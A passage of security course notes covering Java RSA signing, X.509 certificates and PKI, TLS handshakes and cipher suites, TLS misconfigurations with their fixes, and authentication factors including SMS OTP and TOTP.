        KeyPairGenerator generator = KeyPairGenerator.getInstance("RSA");
        generator.initialize(2048);
        return generator.generateKeyPair();
    }
    
    /**
     * Sign data with private key
     */
    public static byte[] sign(byte[] data, PrivateKey privateKey) throws Exception {
        Signature signature = Signature.getInstance(ALGORITHM);
        signature.initSign(privateKey);
        signature.update(data);
        return signature.sign();
    }
    
    /**
     * Verify signature with public key
     */
    public static boolean verify(byte[] data, byte[] signatureBytes, 
                                  PublicKey publicKey) throws Exception {
        Signature signature = Signature.getInstance(ALGORITHM);
        signature.initVerify(publicKey);
        signature.update(data);
        return signature.verify(signatureBytes);
    }
    
    public static void main(String[] args) throws Exception {
        // Generate keys
        KeyPair keyPair = generateKeyPair();
        
        // Message to sign
        String message = "Transfer $1000 to Bob";
        byte[] messageBytes = message.getBytes("UTF-8");
        
        // Sign with private key
        byte[] signatureBytes = sign(messageBytes, keyPair.getPrivate());
        System.out.println("Signature: " + 
            Base64.getEncoder().encodeToString(signatureBytes));
        
        // Verify with public key
        boolean valid = verify(messageBytes, signatureBytes, keyPair.getPublic());
        System.out.println("Signature valid: " + valid);  // true
        
        // Tamper with message
        String tampered = "Transfer $10000 to Attacker";
        boolean tamperedValid = verify(
            tampered.getBytes("UTF-8"), signatureBytes, keyPair.getPublic()
        );
        System.out.println("Tampered valid: " + tamperedValid);  // false!
    }
}
```

### Where Signatures Are Used
```
1. CODE SIGNING
   • JAR files signed by developers
   • Android APKs must be signed
   • Windows executables (.exe) signed
   → Proves code comes from trusted source

2. JWT TOKENS
   • JWT signature proves token wasn't modified
   • Server signs with private key
   • Anyone can verify with public key (RS256)
   → Session 7 covers this in depth

3. TLS CERTIFICATES
   • Certificate Authority signs your certificate
   • Browser verifies signature
   → Coming up in this session!

4. GIT COMMITS
   • Developers sign commits with GPG
   • Proves who made the commit
   → "Verified" badge on GitHub

5. DOCUMENTS
   • PDF digital signatures
   • DocuSign, Adobe Sign
   → Legal validity of electronic signatures
```

---

## 2. CERTIFICATES - Digital Identity Cards

### The Trust Problem

PROBLEM: How does Bob know he has Alice's REAL public key?

Attacker could say: "Here's Alice's public key" (but it's actually attacker's key!)

      Alice's Real Key: 🔓A
      Attacker's Key:   🔓X

Bob thinks he has 🔓A but actually has 🔓X
Now attacker can:
  • Decrypt messages Bob sends to "Alice"
  • Sign messages pretending to be Alice

==This is a **MAN-IN-THE-MIDDLE** attack.==


### Certificates Solve This

A CERTIFICATE is a SIGNED statement saying: "This public key belongs to this identity"

```
┌─────────────────────────────────────────────────────────────────────────┐
│                        X.509 CERTIFICATE                                │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Subject: CN=www.google.com, O=Google LLC, L=Mountain View, ST=CA, C=US │
│                                                                         │
│  Issuer: CN=GTS CA 1C3, O=Google Trust Services LLC, C=US               │
│                                                                         │
│  Valid From: 2024-01-01                                                 │
│  Valid To:   2024-03-31                                                 │
│                                                                         │
│  Public Key: (RSA 2048-bit)                                             │
│  30 82 01 0a 02 82 01 01 00 bb 21 e9 b5 c6 3b 5c ...                   │
│                                                                         │
│  Signature Algorithm: SHA256withRSA                                     │
│  Signature: (signed by Issuer's private key)                            │
│  4a 7c 9d 2f 8b 5e 1a 3c ...                                           │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

Translation:
"Google Trust Services vouches that this public key belongs to www.google.com"
"If you trust Google Trust Services, you can trust this certificate"

### Certificate Fields Explained
```
┌──────────────────┬───────────────────────────────────────────────────────┐
│ Field            │ Meaning                                               │
├──────────────────┼───────────────────────────────────────────────────────┤
│ Subject          │ WHO this certificate is for                           │
│   CN             │ Common Name (domain name or entity name)              │
│   O              │ Organization                                          │
│   OU             │ Organizational Unit                                   │
│   L              │ Locality (city)                                       │
│   ST             │ State/Province                                        │
│   C              │ Country                                               │
├──────────────────┼───────────────────────────────────────────────────────┤
│ Issuer           │ WHO signed this certificate (the CA)                  │
├──────────────────┼───────────────────────────────────────────────────────┤
│ Serial Number    │ Unique ID from the issuer                             │
├──────────────────┼───────────────────────────────────────────────────────┤
│ Validity Period  │ Not Before / Not After dates                          │
├──────────────────┼───────────────────────────────────────────────────────┤
│ Public Key       │ The actual public key being certified                 │
├──────────────────┼───────────────────────────────────────────────────────┤
│ Extensions       │ Additional info (key usage, SAN, etc.)                │
│   SAN            │ Subject Alternative Names (additional domains)        │
│   Key Usage      │ What the key can be used for                          │
├──────────────────┼───────────────────────────────────────────────────────┤
│ Signature        │ CA's signature over all the above                     │
└──────────────────┴───────────────────────────────────────────────────────┘
```

---

## 3. PKI - Public Key Infrastructure

### The Chain of Trust

THE QUESTION: Why should I trust Google Trust Services?

ANSWER: Because MY BROWSER trusts them!

Browsers/OS come with PRE-INSTALLED "Root Certificates" These are Certificate Authorities (CAs) that browsers trust BY DEFAULT.


```
┌─────────────────────────────────────────────────────────────────────────┐
│                      CERTIFICATE CHAIN                                  │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  ┌─────────────────────────────────────────┐                           │
│  │         ROOT CA CERTIFICATE             │  ← Pre-installed in       │
│  │   Subject: DigiCert Global Root CA      │     browser/OS            │
│  │   Issuer:  DigiCert Global Root CA      │     (SELF-SIGNED)         │
│  │   (Self-signed - trusts itself)         │                           │
│  └────────────────┬────────────────────────┘                           │
│                   │ Signs ↓                                             │
│  ┌────────────────▼────────────────────────┐                           │
│  │      INTERMEDIATE CA CERTIFICATE        │  ← Signed by Root         │
│  │   Subject: DigiCert TLS RSA SHA256 CA   │                           │
│  │   Issuer:  DigiCert Global Root CA      │                           │
│  └────────────────┬────────────────────────┘                           │
│                   │ Signs ↓                                             │
│  ┌────────────────▼────────────────────────┐                           │
│  │        END-ENTITY CERTIFICATE           │  ← Your website's cert    │
│  │   Subject: www.example.com              │     Signed by Intermediate│
│  │   Issuer:  DigiCert TLS RSA SHA256 CA   │                           │
│  └─────────────────────────────────────────┘                           │
│                                                                         │
│  VERIFICATION (bottom-up):                                              │
│  1. Is www.example.com signed by DigiCert TLS RSA SHA256 CA? ✓         │
│  2. Is DigiCert TLS RSA SHA256 CA signed by DigiCert Global Root? ✓    │
│  3. Is DigiCert Global Root in my trusted store? ✓                     │
│  4. CHAIN VERIFIED! ✅                                                  │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Why Intermediate CAs?

ROOT CA private key is EXTREMELY valuable.
If compromised, attacker can impersonate ANY website.

PROTECTION STRATEGY:
- Root CA kept OFFLINE in vault (air-gapped)
- Root only signs Intermediate CA certificates (rarely)
- Intermediate CAs do daily signing operations
- If Intermediate is compromised, revoke it (Root is safe)

This is DEFENSE IN DEPTH applied to PKI!


### Types of Certificates
```
┌─────────────────┬────────────────────────────────────────────────────────┐
│ Type            │ What CA Verifies                                       │
├─────────────────┼────────────────────────────────────────────────────────┤
│ DV              │ Domain Validation                                      │
│ (Domain)        │ • You control the domain (DNS or email check)          │
│                 │ • Cheapest, fastest (minutes)                          │
│                 │ • Let's Encrypt provides FREE DV certs                 │
│                 │ • Good for: blogs, personal sites, APIs                │
├─────────────────┼────────────────────────────────────────────────────────┤
│ OV              │ Organization Validation                                │
│ (Organization)  │ • Domain ownership + organization exists               │
│                 │ • CA verifies business registration                    │
│                 │ • Days to issue                                        │
│                 │ • Good for: business websites                          │
├─────────────────┼────────────────────────────────────────────────────────┤
│ EV              │ Extended Validation                                    │
│ (Extended)      │ • Strictest verification (legal, operational, physical)│
│                 │ • Weeks to issue, most expensive                       │
│                 │ • Used to show green bar (browsers removed this)       │
│                 │ • Good for: banks, e-commerce (regulatory requirement) │
└─────────────────┴────────────────────────────────────────────────────────┘

FOR MOST APPLICATIONS: DV certificates (Let's Encrypt) are sufficient!
```

---

## 4. TLS/SSL HANDSHAKE - How HTTPS Works

### The Big Picture

HTTPS = HTTP + TLS

Before any HTTP data is sent, TLS handshake establishes:
1. AUTHENTICATION: Server proves its identity (certificate)
2. KEY EXCHANGE: Client and server agree on encryption keys
3. ENCRYPTION: All subsequent data is encrypted

```
┌──────────┐                                        ┌──────────┐
│  CLIENT  │                                        │  SERVER  │
│ (Browser)│                                        │ (Website)│
└────┬─────┘                                        └────┬─────┘
     │                                                   │
     │  ══════════ TLS HANDSHAKE (unencrypted) ═══════  │
     │                                                   │
     │──────────────── ClientHello ─────────────────────►│
     │                                                   │
     │◄─────────────── ServerHello ──────────────────────│
     │◄─────────────── Certificate ──────────────────────│
     │◄─────────────── ServerHelloDone ──────────────────│
     │                                                   │
     │──────────────── ClientKeyExchange ───────────────►│
     │──────────────── ChangeCipherSpec ────────────────►│
     │──────────────── Finished ────────────────────────►│
     │                                                   │
     │◄─────────────── ChangeCipherSpec ─────────────────│
     │◄─────────────── Finished ─────────────────────────│
     │                                                   │
     │  ═══════════ APPLICATION DATA (encrypted) ══════  │
     │                                                   │
     │◄════════════════ GET /index.html ════════════════►│
     │◄════════════════ HTTP Response ══════════════════►│
     │                                                   │
```

### TLS 1.2 Handshake Step-by-Step
```
STEP 1: CLIENT HELLO
┌─────────────────────────────────────────────────────────────────────────┐
│ Client → Server                                                         │
├─────────────────────────────────────────────────────────────────────────┤
│ "Hi! I want to connect securely. Here's what I support:"                │
│                                                                         │
│ • TLS Version: 1.2, 1.3                                                 │
│ • Cipher Suites: TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384,                 │
│                  TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256, ...             │
│ • Compression Methods: null                                             │
│ • Random: 32 bytes of random data (for key derivation)                  │
│ • Extensions: SNI (server name), supported_groups, etc.                 │
└─────────────────────────────────────────────────────────────────────────┘

STEP 2: SERVER HELLO
┌─────────────────────────────────────────────────────────────────────────┐
│ Server → Client                                                         │
├─────────────────────────────────────────────────────────────────────────┤
│ "Got it! Let's use these:"                                              │
│                                                                         │
│ • TLS Version: 1.2                                                      │
│ • Cipher Suite: TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384                   │
│ • Random: 32 bytes of random data (server's contribution)               │
│ • Session ID: (for session resumption)                                  │
└─────────────────────────────────────────────────────────────────────────┘

STEP 3: CERTIFICATE
┌─────────────────────────────────────────────────────────────────────────┐
│ Server → Client                                                         │
├─────────────────────────────────────────────────────────────────────────┤
│ "Here's my certificate chain. Verify my identity!"                      │
│                                                                         │
│ • Server Certificate (www.example.com)                                  │
│ • Intermediate CA Certificate                                           │
│ • (Root CA is already in client's trust store)                          │
└─────────────────────────────────────────────────────────────────────────┘

Client verifies:
✓ Certificate chain signatures valid
✓ Certificate not expired
✓ Certificate not revoked (OCSP/CRL)
✓ Domain name matches (www.example.com)
✓ Root CA is trusted

STEP 4: KEY EXCHANGE (ECDHE)
┌─────────────────────────────────────────────────────────────────────────┐
│ Both parties perform Elliptic Curve Diffie-Hellman                      │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│ Server: Generates ECDH key pair, sends public part                      │
│ Client: Generates ECDH key pair, sends public part                      │
│                                                                         │
│ MAGIC: Both can now compute the SAME shared secret!                     │
│        But anyone watching the exchange CANNOT compute it.              │
│                                                                         │
│ Shared Secret + Client Random + Server Random                           │
│                      ↓                                                  │
│              Master Secret                                              │
│                      ↓                                                  │
│         Session Keys (encryption + MAC)                                 │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘

STEP 5: FINISHED
┌─────────────────────────────────────────────────────────────────────────┐
│ Both sides send "Finished" message encrypted with new keys              │
├─────────────────────────────────────────────────────────────────────────┤
│ • Proves both sides derived the same keys                               │
│ • Contains hash of entire handshake (prevents tampering)                │
│ • If either side's Finished is wrong → handshake fails                  │
└─────────────────────────────────────────────────────────────────────────┘

🎉 HANDSHAKE COMPLETE - All subsequent data is encrypted!
```

### TLS 1.3 - Faster and More Secure
```
TLS 1.3 (2018) improvements:

1. FASTER: 1-RTT handshake (vs 2-RTT in TLS 1.2)
   • Client sends key share in first message
   • Connection established in ONE round trip

2. MORE SECURE:
   • Removed insecure algorithms (RSA key exchange, CBC, SHA-1)
   • Only AEAD ciphers (AES-GCM, ChaCha20-Poly1305)
   • Forward secrecy REQUIRED (ECDHE always)

3. 0-RTT RESUMPTION:
   • Returning clients can send data immediately
   • (With replay attack considerations)

┌──────────┐                                        ┌──────────┐
│  CLIENT  │                                        │  SERVER  │
└────┬─────┘                                        └────┬─────┘
     │                                                   │
     │─── ClientHello + KeyShare ───────────────────────►│
     │                                                   │
     │◄── ServerHello + KeyShare + Cert + Finished ──────│
     │                                                   │
     │─── Finished ─────────────────────────────────────►│
     │                                                   │
     │◄═══════════ Encrypted Data ═════════════════════►│
     │                                                   │

Only 1 round trip! (TLS 1.2 needs 2)
```

---

## 5. CIPHER SUITES - What Gets Negotiated

### Anatomy of a Cipher Suite
```
TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384
│    │     │        │   │   │    │
│    │     │        │   │   │    └── PRF Hash (key derivation)
│    │     │        │   │   │
│    │     │        │   │   └── AEAD Mode (authenticated encryption)
│    │     │        │   │
│    │     │        │   └── Key Size (256-bit)
│    │     │        │
│    │     │        └── Bulk Encryption Algorithm
│    │     │
│    │     └── Authentication (certificate signature verification)
│    │
│    └── Key Exchange Algorithm
│
└── Protocol


COMPONENTS:
- Key Exchange: ECDHE (Elliptic Curve Diffie-Hellman Ephemeral)
  - Creates shared secret
  - "Ephemeral" = new keys each session (forward secrecy)

- Authentication: RSA
  - How server proves identity (certificate signature type)

- Bulk Encryption: AES_256_GCM
  - Encrypts actual data
  - GCM = Galois/Counter Mode (authenticated encryption)

- PRF Hash: SHA384
  - Used for key derivation and handshake integrity
```

### Recommended Cipher Suites (2024)
```
✅ STRONG - USE THESE:

TLS 1.3 (only uses strong ciphers):
- TLS_AES_256_GCM_SHA384
- TLS_AES_128_GCM_SHA256
- TLS_CHACHA20_POLY1305_SHA256

TLS 1.2 (if needed for compatibility):
- TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384
- TLS_ECDHE_RSA_WITH_AES_128_GCM_SHA256
- TLS_ECDHE_ECDSA_WITH_AES_256_GCM_SHA384


❌ WEAK - DISABLE THESE:

- Anything with RSA key exchange (no forward secrecy):
  TLS_RSA_WITH_AES_256_CBC_SHA

- Anything with CBC mode (padding oracle attacks):
  TLS_ECDHE_RSA_WITH_AES_256_CBC_SHA

- Anything with 3DES, RC4, DES:
  TLS_RSA_WITH_3DES_EDE_CBC_SHA

- Anything with MD5 or SHA-1:
  TLS_RSA_WITH_AES_128_CBC_SHA (uses SHA-1)
  
- NULL ciphers (no encryption!):
  TLS_RSA_WITH_NULL_SHA
```

---

## 6. FORWARD SECRECY - Protecting Past Sessions
```
THE PROBLEM (without forward secrecy):

┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│  2024: Attacker records encrypted TLS traffic                           │
│        (can't decrypt yet, but stores it)                               │
│                                                                         │
│  2030: Attacker steals server's private key                             │
│        (through hack, insider, quantum computer)                        │
│                                                                         │
│  RESULT: Attacker can decrypt ALL recorded traffic from 2024!           │
│          Passwords, credit cards, messages - everything!                │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘


THE SOLUTION (with forward secrecy - ECDHE):

┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│  Each session uses EPHEMERAL (temporary) keys for encryption.           │
│  Server's long-term private key only used for AUTHENTICATION.           │
│                                                                         │
│  Session 1: Ephemeral key K1 (discarded after session)                  │
│  Session 2: Ephemeral key K2 (discarded after session)                  │
│  Session 3: Ephemeral key K3 (discarded after session)                  │
│                                                                         │
│  Even if server's private key is stolen:                                │
│  • Attacker can impersonate server for FUTURE connections               │
│  • Attacker CANNOT decrypt PAST sessions (keys are gone!)               │
│                                                                         │
│  This is FORWARD SECRECY (also called Perfect Forward Secrecy / PFS)    │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘

ECDHE = Elliptic Curve Diffie-Hellman EPHEMERAL
        ────────────────────────────────────────
        The "E" is the important part!
```

---

## 7. COMMON TLS MISCONFIGURATIONS
```
┌─────────────────────────────────────────────────────────────────────────┐
│ ❌ MISCONFIGURATION 1: Supporting Old TLS Versions                      │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│ WRONG:                                                                  │
│ server.ssl.enabled-protocols=TLSv1,TLSv1.1,TLSv1.2                     │
│                                                                         │
│ WHY BAD:                                                                │
│ • TLS 1.0 has BEAST, POODLE vulnerabilities                            │
│ • TLS 1.1 has no modern cipher support                                  │
│ • Attacker can force downgrade to weak version                          │
│                                                                         │
│ CORRECT:                                                                │
│ server.ssl.enabled-protocols=TLSv1.2,TLSv1.3                           │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘

┌─────────────────────────────────────────────────────────────────────────┐
│ ❌ MISCONFIGURATION 2: Weak Cipher Suites                               │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│ WRONG:                                                                  │
│ server.ssl.ciphers=TLS_RSA_WITH_AES_128_CBC_SHA,... (RSA key exchange) │
│                                                                         │
│ WHY BAD:                                                                │
│ • No forward secrecy                                                    │
│ • CBC mode vulnerable to padding oracles                                │
│                                                                         │
│ CORRECT:                                                                │
│ server.ssl.ciphers=TLS_ECDHE_RSA_WITH_AES_256_GCM_SHA384,...           │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘

┌─────────────────────────────────────────────────────────────────────────┐
│ ❌ MISCONFIGURATION 3: Missing Intermediate Certificates                │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│ WRONG:                                                                  │
│ Only installing end-entity certificate, not the chain                   │
│                                                                         │
│ WHY BAD:                                                                │
│ • Some clients can't build the chain                                    │
│ • Results in "certificate not trusted" errors                           │
│                                                                         │
│ CORRECT:                                                                │
│ Install full chain: End-entity + Intermediate(s)                        │
│ (Root CA is NOT included - client has it)                               │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘

┌─────────────────────────────────────────────────────────────────────────┐
│ ❌ MISCONFIGURATION 4: Expired Certificates                             │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│ WHY IT HAPPENS:                                                         │
│ • Certificates expire (90 days for Let's Encrypt, 1 year for others)   │
│ • No monitoring/alerting in place                                       │
│ • Manual renewal forgotten                                              │
│                                                                         │
│ SOLUTION:                                                               │
│ • Automate renewal (certbot, ACME protocol)                            │
│ • Monitor certificate expiration                                        │
│ • Alert 30 days before expiry                                          │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘

┌─────────────────────────────────────────────────────────────────────────┐
│ ❌ MISCONFIGURATION 5: Missing HSTS Header                              │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│ WRONG: No HSTS header, relying only on redirect HTTP → HTTPS           │
│                                                                         │
│ WHY BAD:                                                                │
│ • First request might be HTTP (interceptable)                           │
│ • SSL stripping attacks possible                                        │
│                                                                         │
│ CORRECT:                                                                │
│ Strict-Transport-Security: max-age=31536000; includeSubDomains         │
│                                                                         │
│ This tells browser: "Always use HTTPS, never try HTTP"                  │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

---
## ✅ SECURITY CHECKLIST FOR SESSION 4
```
□ Understand difference between signing (private key) and verification (public key)
□ Know the certificate chain: Root CA → Intermediate CA → End-entity
□ Use TLS 1.2 minimum, prefer TLS 1.3
□ Only enable strong cipher suites (ECDHE + AES-GCM)
□ Ensure forward secrecy (ephemeral key exchange)
□ Install complete certificate chain (not just end-entity)
□ Monitor certificate expiration
□ Implement HSTS header
□ Use automated certificate renewal (Let's Encrypt + certbot)
□ Test TLS configuration with SSL Labs
```

---

## 🚫 COMMON MISTAKES
```
1. "Self-signed certificates are fine for production"
   → Browsers will show scary warnings. Users will ignore ALL warnings.
   → Get a real certificate (Let's Encrypt is FREE).

2. "We support TLS 1.0 for compatibility"
   → TLS 1.0 has known vulnerabilities. Drop it.
   → Any system still requiring TLS 1.0 has bigger problems.

3. "RSA key exchange is fine"
   → No forward secrecy. Use ECDHE.

4. "We'll renew certificates manually"
   → You'll forget. It's 2 AM on Saturday. Site goes down.
   → AUTOMATE certificate renewal.

5. "Certificate pinning will make us more secure"
   → Only if you have operational maturity to manage it.
   → Most apps should NOT pin (too risky operationally).

6. "Our internal APIs don't need TLS"
   → Zero Trust: encrypt everything, even internal traffic.
```

---


##  SESSION 4 COMPLETE

**Key Takeaways:**
- Digital signatures prove authenticity, integrity, and non-repudiation
- Certificates bind public keys to identities, signed by trusted CAs
- Certificate chains establish trust: Root → Intermediate → End-entity
- TLS handshake authenticates server and establishes encrypted channel
- Forward secrecy (ECDHE) protects past sessions if keys are later compromised
- TLS 1.3 is faster and more secure than TLS 1.2
- Automate certificate management to prevent outages
---

# AUTHENTICATION FUNDAMENTALS Who Are You? Proving Identity in the Digital World


## 1. THE THREE PILLARS: Identification, Authentication, Authorization

```
These three terms are often confused. Let's fix that forever.

┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│  IDENTIFICATION: "Who are you claiming to be?"                          │
│  ───────────────────────────────────────────                            │
│  • Username, email, employee ID                                         │
│  • Just a CLAIM - no proof yet                                          │
│  • Example: "I am deniz@company.com"                                    │
│                                                                         │
│                          ↓                                              │
│                                                                         │
│  AUTHENTICATION: "Prove it!"                                            │
│  ─────────────────────────                                              │
│  • Password, fingerprint, security key                                  │
│  • VERIFIES the claimed identity                                        │
│  • Example: "Here's my password: ********"                              │
│                                                                         │
│                          ↓                                              │
│                                                                         │
│  AUTHORIZATION: "What are you allowed to do?"                           │
│  ──────────────────────────────────────────                             │
│  • Permissions, roles, access rights                                    │
│  • DETERMINES what actions are permitted                                │
│  • Example: "Deniz can read orders but not delete users"                │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Real-World Analogy

```
AIRPORT SECURITY:

┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│  1. IDENTIFICATION                                                      │
│     Guard: "Name please?"                                               │
│     You: "Deniz" (claim)                                         │
│                                                                         │
│  2. AUTHENTICATION                                                      │
│     Guard: "Show me your passport"                                      │
│     You: [Shows passport with photo] (proof)                            │
│     Guard: [Compares face to photo] ✓                                   │
│                                                                         │
│  3. AUTHORIZATION                                                       │
│     Guard: "Your boarding pass says Gate B12, Economy"                  │
│     You: Can board flight at B12                                        │
│     You: Cannot enter First Class lounge (not authorized)               │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### In Your Spring Boot Application

java

```java
// ═══════════════════════════════════════════════════════════════════════
// THE THREE STEPS IN CODE
// ═══════════════════════════════════════════════════════════════════════

@RestController
@RequestMapping("/api")
public class OrderController {

    // STEP 1: IDENTIFICATION
    // User claims identity by sending username in login request
    @PostMapping("/login")
    public TokenResponse login(@RequestBody LoginRequest request) {
        String username = request.getUsername();  // "I am deniz@company.com"
        String password = request.getPassword();
        
        // STEP 2: AUTHENTICATION
        // Verify the claim is true
        Authentication auth = authenticationManager.authenticate(
            new UsernamePasswordAuthenticationToken(username, password)
        );
        // If we reach here, identity is VERIFIED
        
        return tokenService.generateToken(auth);
    }
    
    // STEP 3: AUTHORIZATION
    // After authentication, check what user can DO
    @GetMapping("/orders")
    @PreAuthorize("hasRole('ORDER_VIEWER')")  // Authorization check
    public List<Order> getOrders() {
        // Only users with ORDER_VIEWER role can access
        return orderService.findAll();
    }
    
    @DeleteMapping("/users/{id}")
    @PreAuthorize("hasRole('USER_ADMIN')")  // Different authorization
    public void deleteUser(@PathVariable Long id) {
        // Only USER_ADMIN can delete users
        userService.delete(id);
    }
}
```

### Common Confusion Points
```
┌─────────────────────────────────────────────────────────────────────────┐
│                        COMMON MISTAKES                                  │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  ❌ "Authentication failed - you're not authorized"                     │
│     → WRONG terminology! Should be "Authentication failed"              │
│                                                                         │
│  ❌ "You're not authenticated to delete users"                          │
│     → WRONG! You ARE authenticated, but NOT AUTHORIZED                  │
│                                                                         │
│  ✅ CORRECT:                                                            │
│     • 401 Unauthorized = Authentication failed (who are you?)           │
│     • 403 Forbidden = Authorization failed (you can't do that)          │
│                                                                         │
│  NOTE: HTTP status code naming is historically confusing:               │
│     • 401 "Unauthorized" really means "Unauthenticated"                 │
│     • 403 "Forbidden" really means "Unauthorized"                       │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

---

## 2. AUTHENTICATION FACTORS - The Three Types
```
AUTHENTICATION FACTORS: Different TYPES of proof

┌─────────────────────────────────────────────────────────────────────────┐
│                                                                         │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │  SOMETHING YOU KNOW (Knowledge Factor)                          │   │
│  ├─────────────────────────────────────────────────────────────────┤   │
│  │  • Password                                                     │   │
│  │  • PIN                                                          │   │
│  │  • Security questions ("Mother's maiden name")                  │   │
│  │  • Pattern (Android lock screen)                                │   │
│  │                                                                 │   │
│  │  WEAKNESSES:                                                    │   │
│  │  • Can be guessed, stolen, phished                              │   │
│  │  • Users reuse passwords across sites                           │   │
│  │  • Can be observed (shoulder surfing)                           │   │
│  │  • Forgotten → account recovery issues                          │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                        │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │  SOMETHING YOU HAVE (Possession Factor)                         │   │
│  ├─────────────────────────────────────────────────────────────────┤   │
│  │  • Phone (SMS code, authenticator app)                          │   │
│  │  • Hardware security key (YubiKey)                              │   │
│  │  • Smart card                                                   │   │
│  │  • Email access (for verification links)                        │   │
│  │                                                                 │   │
│  │  WEAKNESSES:                                                    │   │
│  │  • Can be lost or stolen                                        │   │
│  │  • SIM swapping attacks (for SMS)                               │   │
│  │  • Email account can be compromised                             │   │
│  │  • Battery/connectivity issues                                  │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                        │
│  ┌─────────────────────────────────────────────────────────────────┐   │
│  │  SOMETHING YOU ARE (Inherence Factor / Biometrics)              │   │
│  ├─────────────────────────────────────────────────────────────────┤   │
│  │  • Fingerprint                                                  │   │
│  │  • Face recognition                                             │   │
│  │  • Iris scan                                                    │   │
│  │  • Voice recognition                                            │   │
│  │  • Typing pattern (behavioral biometrics)                       │   │
│  │                                                                 │   │
│  │  WEAKNESSES:                                                    │   │
│  │  • Cannot be changed if compromised!                            │   │
│  │  • Privacy concerns                                             │   │
│  │  • False positives/negatives                                    │   │
│  │  • Can be spoofed (photos, fingerprint molds)                   │   │
│  └─────────────────────────────────────────────────────────────────┘   │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### Factor Strength Comparison
```
SINGLE FACTOR (Weak):
Password only → Phished in seconds

TWO FACTORS (Strong):
Password + Phone → Attacker needs BOTH

THREE FACTORS (Very Strong):
Password + Phone + Fingerprint → Used for high-security (banks, military)


┌─────────────────┬────────────────────────────────────────────────────────┐
│ Attack          │ Factors Defeated                                       │
├─────────────────┼────────────────────────────────────────────────────────┤
│ Phishing        │ Know ✓, Have ✗ (TOTP), Are ✗                          │
│ Password leak   │ Know ✓, Have ✗, Are ✗                                 │
│ Phone theft     │ Know ✗, Have ✓, Are ✗ (if PIN protected)              │
│ SIM swap        │ Know ✗, Have ✓ (SMS only), Are ✗                      │
│ Physical attack │ Know ?, Have ✓, Are ? (coercion)                      │
└─────────────────┴────────────────────────────────────────────────────────┘

KEY INSIGHT: Each factor has different attack vectors.
             Combining factors provides LAYERED protection.
```

---

## 3. MULTI-FACTOR AUTHENTICATION (MFA) METHODS

### SMS OTP (One-Time Password)
```
┌─────────────────────────────────────────────────────────────────────────┐
│                        SMS OTP (⚠️ WEAKEST MFA)                         │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  FLOW:                                                                  │
│  1. User enters password                                                │
│  2. Server sends 6-digit code via SMS                                   │
│  3. User enters code                                                    │
│  4. Server verifies code                                                │
│                                                                         │
│  VULNERABILITIES:                                                       │
│  • SIM Swapping: Attacker convinces carrier to transfer your number     │
│  • SS7 Attacks: Telecom protocol vulnerabilities intercept SMS          │
│  • Malware: Phone malware reads incoming SMS                            │
│  • Social Engineering: "I'm from IT, read me the code"                  │
│                                                                         │
│  VERDICT: Better than nothing, but use TOTP or hardware keys instead    │
│                                                                         │
│  NIST RECOMMENDATION: SMS is "RESTRICTED" authenticator                 │
│                       (acceptable but not preferred)                    │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
```

### TOTP (Time-based One-Time Password)
```
┌─────────────────────────────────────────────────────────────────────────┐
│                        TOTP (✅ RECOMMENDED)                            │
├─────────────────────────────────────────────────────────────────────────┤
│                                                                         │
│  Apps: Google Authenticator, Authy, Microsoft Authenticator, 1Password  │
│                                                                         │
│  HOW IT WORKS:                                                          │
│  ┌─────────────────────────────────────────────────────────────────┐    │
│  │                                                                 │    │
│  │  Setup (once):                                                  │    │
│  │  • Server generates random SECRET KEY (e.g., "JBSWY3DPEHPK3PXP")│    │
│  │  • Server shows QR code containing the secret                   │    │
│  │  • User scans QR code with authenticator app                    │    │
│  │  • Both server and app now share the SECRET                     │    │
│  │                                                                 │    │
│  │  Login (every time):                                            │    │
│  │  • App computes: TOTP = HMAC-SHA1(secret, time/30) → 6 digits   │    │
│  │  • Server computes SAME thing                                   │    │
│  │  • If codes match → authenticated                               │    │
│  │                                                                 │    │
│  │  Time Window: Code changes every 30 seconds                     │    │
│  │  Server accepts: current code ± 1 window (for clock drift)      │    │
│  │                                                                 │    │
│  └─────────────────────────────────────────────────────────────────┘    │
│                                                                         │
│  ADVANTAGES:                                                            │
│  • Works offline (no SMS network needed)                                │
│  • No SIM swap vulnerability                                            │
│  • Standardized (RFC 6238)                                              │
│                                                                         │
│  VULNERABILITIES:                                                       │
│  • Phishable: User can be tricked into entering code on fake site       │
│  • Secret theft: If server's secret DB is stolen, all TOTP compromised  │
│                                                                         │
└─────────────────────────────────────────────────────────────────────────┘
````

